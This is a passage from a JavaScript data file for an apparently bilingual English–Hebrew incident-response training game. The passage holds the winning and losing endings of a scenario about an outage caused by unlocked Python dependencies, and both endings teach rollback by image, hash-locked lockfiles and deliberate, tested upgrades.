          feedback: { en: "In a year you are 40 CVEs behind and the eventual upgrade is a multi-month migration.", he: "בעוד שנה אתה 40 CVEs מאחור, והשדרוג שבסוף יגיע הוא מיגרציה של כמה חודשים." } }
      ]
    },
    win: {
      text: { en: "Resolved. Rollback by image in minutes, root cause found by diffing installed packages, a full lockfile with hashes installed with --frozen, one image promoted by digest, and dependency updates moved into tested weekly PRs. Postmortem action item: lint that fails CI when requirements are not fully locked.", he: "נפתר. rollback לפי image תוך דקות, שורש הבעיה נמצא בהשוואה של החבילות המותקנות, lockfile מלא עם hashes שמותקן עם --frozen, image אחד שמקודם לפי digest, ועדכוני תלויות שעברו ל-PRs שבועיים עם בדיקות. משימה מה-postmortem: בדיקה שמכשילה את ה-CI כשה-requirements לא נעולים במלואם." },
      end: "win"
    },
    lose: {
      text: { en: "The incident ran long, or the fix left the next one primed. The lesson: an unlocked dependency graph means every build is a new, untested release. Roll back by artifact, diff what got installed, lock everything with hashes, and make upgrades deliberate.", he: "התקלה נמשכה זמן רב, או שהתיקון השאיר את הבאה מוכנה לפיצוץ. הלקח: גרף תלויות לא נעול פירושו שכל build הוא release חדש שלא נבדק. עושים rollback לפי artifact, משווים מה הותקן, נועלים הכל עם hashes, והופכים שדרוגים למכוונים." },
      end: "lose"
    }
  },
  lessons: ["py-packaging-envs"]
});
